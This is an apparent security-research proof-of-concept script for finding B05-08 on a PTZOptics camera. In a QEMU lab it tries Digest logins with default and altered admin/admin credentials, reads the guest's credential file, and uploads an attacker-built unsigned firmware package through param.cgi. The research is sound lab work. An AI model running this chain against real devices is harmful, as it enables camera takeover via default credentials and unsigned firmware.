#!/usr/bin/env python3
"""B05-08 (PTZOptics Move SE 20X) PoC driver - full-system QEMU, vendor userland unmodified.

Boots the vendor initramfs (poc/build_initramfs.sh) on qemu-system-arm / virt with the Debian
armmp kernel, waits for the vendor lighttpd and records (transcript.txt + console.log):
  * guest state over the lab console: vendor processes, factory-default /data/passwd.conf
  * GET /cgi-bin/param.cgi without credentials -> 401 + Digest challenge
  * Digest login attempts with admin/admin (stock formula + controlled variants), each one after
    a lighttpd restart, so that the vendor auth error log can be read
Result on 2026-12-29: none of the attempts is accepted by the emulated vendor lighttpd, so the
script stops with "no Digest variant was accepted" before the upload steps. The upload itself is
proven at Level 2 with poc/l2_param_cgi.sh. Kept as the record of what was tried.

usage: python3 emu_poc.py --lab <dir with system.cpio> --out <new evidence dir>
Only files below --out (and the two PoC inputs next to it) are written. One VM at a time;
it is always terminated at exit.

Lab-only additions to the vendor system (each one is announced in the transcript):
  * 2nd serial port ttyAMA1 running /bin/sh (inittab) - to read guest state
  * /sbin/reboot hook - logs and ignores the updater's `sync && reboot`
  * lighttpd restarted with a copy of its own config in which only server.errorlog is set,
    so that the vendor's auth error messages can be read (the stock config logs nowhere)
"""
import argparse
import hashlib
import http.client
import re
import secrets
import shlex
import socket
import subprocess
import time
import zipfile
from pathlib import Path

KERNEL = Path.home() / "datasets/kernels/arm_virt/vmlinuz-6.1.0-50-armmp"
GUEST_IP = "192.168.100.88"          # vendor default (DHCP start address of the QEMU slirp net)
VMNAME = "B05-08-poc"
PKG_NAME = "V60SS_F63.HI_V9.1.44_poc.img"
MARKER = "etc/poc_marker_B05-08"
NOTE = "B05-08 PoC: attacker-built package accepted by the vendor upgrade path (no signature)\n"
CGI = "/cgi-bin/param.cgi"


def make_package(path):
    """Attacker-built look-alike of the vendor container layout (outer ZIP of V60SS_F63.HI_*.img)."""
    with zipfile.ZipFile(path, "w", zipfile.ZIP_STORED) as zf:
        zf.writestr("dev/MBOOT", "B05-08 PoC: attacker-controlled IPL placeholder\n")
        zf.writestr("dev/RECOVER", "B05-08 PoC: attacker-controlled recovery kernel placeholder\n")
        zf.writestr("dev/rootfs-recovery.img_s", "B05-08 PoC: attacker-controlled recovery rootfs\n")
        zf.writestr("dev/compatible_version_flag", "")
        zf.writestr("userdata/upgrade.img", "B05-08 PoC: inner package placeholder\n")
        zf.writestr(MARKER, NOTE)
    return hashlib.md5(path.read_bytes()).hexdigest()


def sha256hex(text):
    return hashlib.sha256(text.encode()).hexdigest()


def parse_challenge(head):
    m = re.search(rb"WWW-Authenticate: Digest (.*)", head)
    if not m:
        return None
    ch = {}
    for k, q, t in re.findall(r'(\w+)\s*=\s*(?:"([^"]*)"|([^\s,]+))', m.group(1).decode("latin1")):
        ch[k] = q or t
    return ch


def digest_header(ch, method, uri, user, pw, mode, algo="SHA-256", uri_field=None, h2_uri=None, ha1=None):
    """RFC 7616 style Digest. mode 'std' = HA1 = H(user:realm:pw) (what the vendor JS sends),
    'tkt' = H(user:pw). uri_field / h2_uri / ha1 allow controlled deviations for probing."""
    realm, nonce, qop = ch["realm"], ch["nonce"], ch.get("qop", "auth")
    H = {"SHA-256": sha256hex, "MD5": lambda t: hashlib.md5(t.encode()).hexdigest()}[algo]
    if ha1 is None:
        ha1 = {"std": lambda: H(f"{user}:{realm}:{pw}"),
               "tkt": lambda: H(f"{user}:{pw}"),                   # realm left out
               }[mode]()
    ha2 = H(f"{method}:{h2_uri or uri}")
    nc, cnonce = "00000001", secrets.token_hex(8)
    resp = H(f"{ha1}:{nonce}:{nc}:{cnonce}:{qop}:{ha2}")
    return (f'Digest username="{user}", realm="{realm}", nonce="{nonce}", uri="{uri_field or uri}", '
            f'algorithm={algo}, response="{resp}", qop={qop}, nc={nc}, cnonce="{cnonce}"')


def multipart(fields, files, boundary="B05-08pocboundary"):
    out = b""
    for k, v in fields:
        out += (f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n').encode()
    for k, (fname, data) in files:
        out += (f'--{boundary}\r\nContent-Disposition: form-data; name="{k}"; '
                f'filename="{fname}"\r\nContent-Type: application/octet-stream\r\n\r\n').encode()
        out += data + b"\r\n"
    return out + f"--{boundary}--\r\n".encode()


def free_port():
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


def live():
    out = subprocess.run(["pgrep", "-a", "qemu-system"], capture_output=True, text=True).stdout
    return [ln for ln in out.splitlines() if VMNAME in ln]


class VM:
    def __init__(self, out, lab):
        self.out, self.lab = Path(out), Path(lab)
        self.ports = {80: free_port(), 5555: free_port()}
        self.ser_port = free_port()          # lab console (2nd UART) on a loopback TCP socket
        self.proc, self.ser, self.n, self.last = None, None, 0, ""
        net = ("user,id=n0,restrict=on,ipv6=off,net=192.168.100.0/24,host=192.168.100.1,"
               f"dhcpstart={GUEST_IP}")
        for g, h in self.ports.items():
            net += f",hostfwd=tcp:127.0.0.1:{h}-{GUEST_IP}:{g}"
        self.cmd = [
            "qemu-system-arm", "-name", VMNAME, "-M", "virt,highmem=off", "-cpu", "cortex-a15",
            "-accel", "tcg", "-m", "768", "-smp", "4", "-no-user-config", "-nodefaults",
            "-no-reboot", "-monitor", "none", "-display", "none", "-serial", "stdio",
            "-serial", f"tcp:127.0.0.1:{self.ser_port},server=on,wait=off",   # lab console
            "-kernel", str(KERNEL), "-initrd", str(self.lab / "system.cpio"),
            "-append", "console=ttyAMA0,115200 earlycon=pl011,mmio32,0x09000000 rdinit=/init "
                       "loglevel=7 panic=-1",
            "-netdev", net, "-device", "virtio-net-device,netdev=n0,mac=52:54:00:05:08:01"]

    def start(self):
        if live():
            raise SystemExit(f"a {VMNAME} VM is already running: {live()}")
        (self.out / "qemu.cmd").write_text(shlex.join(self.cmd) + "\n")
        self.console = (self.out / "console.log").open("wb")
        self.err = (self.out / "qemu.stderr").open("wb")
        self.proc = subprocess.Popen(self.cmd, stdin=subprocess.DEVNULL, stdout=self.console,
                                     stderr=self.err)
        for _ in range(60):
            try:
                self.ser = socket.create_connection(("127.0.0.1", self.ser_port), timeout=1.0)
                break
            except OSError:
                time.sleep(0.25)
        if self.ser is None:
            raise SystemExit("could not connect to the guest serial console")

    def console_text(self):
        self.console.flush()
        return (self.out / "console.log").read_bytes().replace(b"\r", b"")

    def wait_console(self, needle, timeout):
        end = time.time() + timeout
        while time.time() < end:
            if needle.encode() in self.console_text():
                return round(time.time() - self.t0, 1)
            if self.proc.poll() is not None:
                raise SystemExit(f"QEMU exited early rc={self.proc.returncode}")
            time.sleep(0.5)
        return None

    def http(self, method, path, body=None, ctype=None, auth=None, timeout=60):
        """Raw HTTP/1.1 request to the forwarded vendor lighttpd; returns (status, head, body)."""
        for _ in range(20):                      # wait for (a restarted) lighttpd
            try:
                c = http.client.HTTPConnection("127.0.0.1", self.ports[80], timeout=timeout)
                hdrs = {"Host": GUEST_IP}
                if ctype:
                    hdrs["Content-Type"] = ctype
                if auth:
                    hdrs["Authorization"] = auth
                c.request(method, path, body=body, headers=hdrs)
                r = c.getresponse()
                data, st = r.read(), r.status
                head = "\r\n".join([f"HTTP/1.1 {r.status} {r.reason}"] +
                                   [f"{k}: {v}" for k, v in r.getheaders()])
                c.close()
                return st, head.encode("latin1"), data
            except OSError:
                time.sleep(1)
        raise SystemExit("vendor lighttpd did not answer")

    def authed(self, method, path, user, pw, body=None, ctype=None, **probe):
        """One authenticated exchange: challenge (401) -> request with Authorization.
        Returns (status, head, body, authorization header used)."""
        st, head, _ = self.http(method, path, body, ctype)
        if st != 401:
            return st, head, b"", ""
        auth = digest_header(parse_challenge(head), method, path, user, pw, "std", **probe)
        st, head, body = self.http(method, path, body, ctype, auth)
        return st, head, body, auth

    def wait_http(self, timeout=200):
        end = time.time() + timeout
        while time.time() < end:
            try:
                st, _, _ = self.http("GET", "/", timeout=8)
                if st == 200:
                    return round(time.time() - self.t0, 1)
            except OSError:
                pass
            if self.proc.poll() is not None:
                raise SystemExit(f"QEMU exited early rc={self.proc.returncode}")
            time.sleep(2)
        return None

    def _read(self, seconds):
        buf = b""
        end = time.time() + seconds
        while time.time() < end:
            try:
                chunk = self.ser.recv(65536)
                if chunk:
                    buf += chunk
                    end = min(end, time.time() + 0.25)
            except (TimeoutError, socket.timeout):
                pass
        return buf.replace(b"\r", b"").decode("utf-8", "replace")

    def sh(self, cmd, timeout=40):
        """Run ONE short shell line in the guest over the lab console (ttyAMA1); return its output."""
        assert len(cmd) <= 78 and "\n" not in cmd, cmd
        self.n += 1
        tag = f"E{self.n}ND"            # typed as E1""ND so the tty echo of it never matches
        typed = f'echo "@@{tag[:2]}""{tag[2:]}@@"'
        self._read(0.3)
        for _ in range(4):              # handshake: the shell must echo a full line first
            self.ser.sendall(b"\necho LAB-READY\n")
            if "\nLAB-READY" in "\n" + self._read(1.0):
                break
        self.ser.sendall(cmd.encode() + b"\n")
        text = self._read(0.6)          # keep: fast commands finish within this window
        self.ser.sendall(typed.encode() + b"\n")
        end = time.time() + timeout
        while time.time() < end:
            text += self._read(1.5)
            if f"\n@@{tag}@@" in "\n" + text:
                break
        out = []
        for ln in text.split("\n"):
            ln = ln.strip()
            for pre in ("/ # ", "> ", "# "):
                if ln.startswith(pre):
                    ln = ln[len(pre):]
            if not ln or ln.strip() == cmd or typed in ln or ln.strip("@") == tag:
                continue
            out.append(re.sub(r"\x1b\[[0-9;]*m", "", ln))
        self.last = "\n".join(out)
        return self.last

    def stop(self):
        if self.proc and self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(10)
            except subprocess.TimeoutExpired:
                self.proc.kill()
                self.proc.wait()
        for f in ("console", "err"):
            getattr(self, f).close()
        return self.proc.returncode


class Recorder:
    def __init__(self, out):
        self.out, self.i = Path(out), 0
        self.t = (self.out / "transcript.txt").open("w")

    def say(self, title, text=""):
        self.t.write(f"\n===== {title} =====\n{text.rstrip()}\n" if text else f"\n===== {title} =====\n")
        self.t.flush()

    def http(self, slug, title, request, st, head, body, max_body=600, auth=""):
        self.i += 1
        (self.out / f"{self.i:02d}_{slug}.txt").write_bytes(head + b"\r\n\r\n" + body)
        shown = body[:max_body].decode("utf-8", "replace")
        more = f"\n... ({len(body)} bytes total)" if len(body) > max_body else ""
        self.say(f"[{self.i}] {title}", f"$ {request}\n<-- {st}\n{head.decode('latin1')}\n"
                 + (f"--- Authorization sent ---\n{auth[:300]}\n" if auth else "")
                 + f"--- body ---\n{shown}{more}\n")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--lab", required=True)
    ap.add_argument("--out", required=True)
    a = ap.parse_args()
    out = Path(a.out)
    out.mkdir(parents=True, exist_ok=False)
    if live():
        raise SystemExit(f"a {VMNAME} VM is already running: {live()}")
    pkg = out.parent / PKG_NAME           # PoC input, kept next to the evidence directory
    md5 = make_package(pkg)
    (out.parent / "poc_wrongmd5.img").write_bytes(
        b"B05-08 PoC: a file whose Content-MD5 is sent wrong on purpose\n")
    rec = Recorder(out)
    vm = VM(out, a.lab)
    rec.say("B05-08 PoC run", f"host date: {time.strftime('%Y-%m-%d %H:%M:%S %z')}\n"
           f"kernel: {KERNEL.name} (Debian armmp 6.1.0-50-armmp), qemu-system-arm virt, cortex-a15, TCG\n"
           f"initramfs sha256: {hashlib.sha256((vm.lab / 'system.cpio').read_bytes()).hexdigest()}")
    rec.say("attacker-built package (no vendor signature, no key; built by emu_poc.py)",
            f"{pkg.name}: {pkg.stat().st_size} bytes, md5 {md5}\n" +
            "\n".join(f"  {i.filename:28s} {i.file_size:6d} bytes" for i in zipfile.ZipFile(pkg).infolist()))
    vm.t0 = time.time()
    vm.start()
    try:
        boot = vm.wait_http()
        url = f"http://127.0.0.1:{vm.ports[80]}"
        rec.say(f"guest web server ready after {boot}s (vendor lighttpd, 127.0.0.1:{vm.ports[80]} -> "
                f"guest {GUEST_IP}:80)")

        def guest(title, cmd):
            vm.sh(cmd)
            rec.say(f"guest> {title}", f"# guest> {cmd}\n{vm.last}")

        def exchange(slug, title, request, *args, **kw):
            st, head, body = vm.http(*args, **kw)
            rec.http(slug, title, request, st, head, body)
            return st

        guest("vendor processes", "ps | grep -E 'lighttpd|upgrade' | grep -v grep")
        guest("factory-default credential file (lighttpd digest auth + TCP 5555 daemon)",
              "cat /data/passwd.conf 2>&1 | grep -v '^$'")
        def lighttpd_restart():
            for c in ["export LD_LIBRARY_PATH=/config/lib:/customer/lib:/data_ext",
                      "kill -9 $(cat /customer/lighttpd/state/lighttpd.pid)",
                      "sleep 1; netstat -lnt | grep ':80 ' || echo PORT80-FREE",
                      "cd /customer/lighttpd/sbin && ./lighttpd -D -f ../config/lighttpd.diag.conf &",
                      "cd /; sleep 3; netstat -lnt | grep ':80 '"]:
                guest("LAB STEP (diagnostic): restart lighttpd with a copy of its config in which "
                      "only server.errorlog is set", c)

        def attempt(name, path, probe, pw="admin"):
            st, head, body, auth = vm.authed("GET", path, "admin", pw, **probe)
            rec.http(f"auth_{name}", f"Digest admin:{pw} - variant {name}", f"GET {path}", st, head,
                     body, max_body=250, auth=auth)
            guest("vendor lighttpd error log", "tail -n 2 /dev/light.err")
            return st

        lighttpd_restart()
        exchange("cgi_noauth", "GET without credentials is refused", f"GET {CGI}?action=list",
                 "GET", CGI + "?action=list")
        good = None
        variants = [
            ("std_noquery", CGI, {}),
            ("std_tkt_ha1", CGI, {"ha1": sha256hex("admin:admin")}),
            ("std_uri_login", CGI, {"uri_field": "/login", "h2_uri": "/login"}),
            ("std_md5_ha1", CGI, {"ha1": hashlib.md5(b"admin:ignored-for-authn-tkt:admin").hexdigest()}),
            ("std_ha1_is_pw", CGI, {"ha1": "admin"}),
            ("std_realm_empty", CGI, {"ha1": sha256hex("admin::admin")}),
        ]
        for name, path, probe in variants:
            if good is None and name != variants[0][0]:
                lighttpd_restart()          # fresh process: no failed-attempt lock, nonce cache clean
            if good is None and attempt(name, path, probe) == 200:
                good = (path, probe)
        if not good:
            raise SystemExit("no Digest variant was accepted by the vendor lighttpd - see error log")
        cgi_path, probe = good
        st, head, body, auth = vm.authed("GET", cgi_path, "admin", "wrongpw", **probe)
        rec.http("cgi_badpw", "control: admin with a wrong password is refused",
                 f"GET {cgi_path}   Digest admin/wrongpw", st, head, body, max_body=250, auth=auth)
        lighttpd_restart()                  # fresh process again for the two uploads

        ctype = "multipart/form-data; boundary=B05-08pocboundary"
        up = f"POST {CGI}   Digest admin:admin, multipart: Content-MD5=000...000; filename=poc_wrongmd5.img"
        body = multipart([("Content-MD5", "0" * 32)],
                         [("filename", ("poc_wrongmd5.img", (out.parent / "poc_wrongmd5.img").read_bytes()))])
        st, head, data, auth = vm.authed("POST", CGI, "admin", "admin", body, ctype, **probe)
        rec.http("upload_badmd5", "upload with a WRONG Content-MD5 -> the only check is the "
                 "uploader's own hash", up, st, head, data, auth=auth)
        guest("after the rejected upload: nothing staged, no upgrade flag", "ls /userdata/; ls /dev/mtd_upgrade")
        up = f"POST {CGI}   Digest admin:admin, multipart: Content-MD5={md5}; filename={PKG_NAME}"
        body = multipart([("Content-MD5", md5)], [("filename", (PKG_NAME, pkg.read_bytes()))])
        st, head, data, auth = vm.authed("POST", CGI, "admin", "admin", body, ctype, **probe)
        rec.http("upload_ok", "ATTACKER-BUILT UNSIGNED package with its own (correct) Content-MD5 "
                 "-> accepted, upgrade triggered", up, st, head, data, auth=auth)
        t = vm.wait_console("@@LAB-REBOOT-HOOK@@", 120)
        rec.say(f"vendor `upgrade` daemon processed the package: its reboot request was seen {t}s "
                "after boot (logged, not executed - lab hook)")
        time.sleep(2)
        for title, cmd in [
            ("upgrade flags raised by param.cgi", "ls -l /dev/mtd_upgrade /dev/onvif_upgrade_flag"),
            ("the uploaded package as stored by param.cgi", f"ls -l /userdata/{PKG_NAME}"),
            ("its md5 equals the Content-MD5 the uploader sent", f"md5sum /userdata/{PKG_NAME}"),
            ("files that the daemon's `unzip -o <pkg> -d /` wrote into the live rootfs",
             f"ls -l /{MARKER} /dev/MBOOT /dev/compatible_version_flag"),
            ("bootloader slot content is the attacker's text", "cat /dev/MBOOT"),
            ("TCP 5555 upgrade daemon is listening too", "netstat -lnt | grep -E ':5555 |:80 '"),
        ]:
            guest(title, cmd)
        pat = re.compile(r"upgrade\.c|unzip|dd if|Archive:|inflating|extracting|LAB-REBOOT|fw_setenv|check_allow")
        lines = [ln for ln in vm.console_text().decode("utf-8", "replace").split("\n") if pat.search(ln)]
        rec.say("vendor `upgrade` daemon + shell on the serial console (ttyAMA0), filtered",
                "\n".join(lines[-45:]))
    finally:
        rc = vm.stop()
        rec.say("VM shut down", f"qemu exit code {rc}\nremaining {VMNAME} VMs: {live() or 'none'}")
        rec.t.close()
    print((out / "transcript.txt").read_text())


if __name__ == "__main__":
    main()
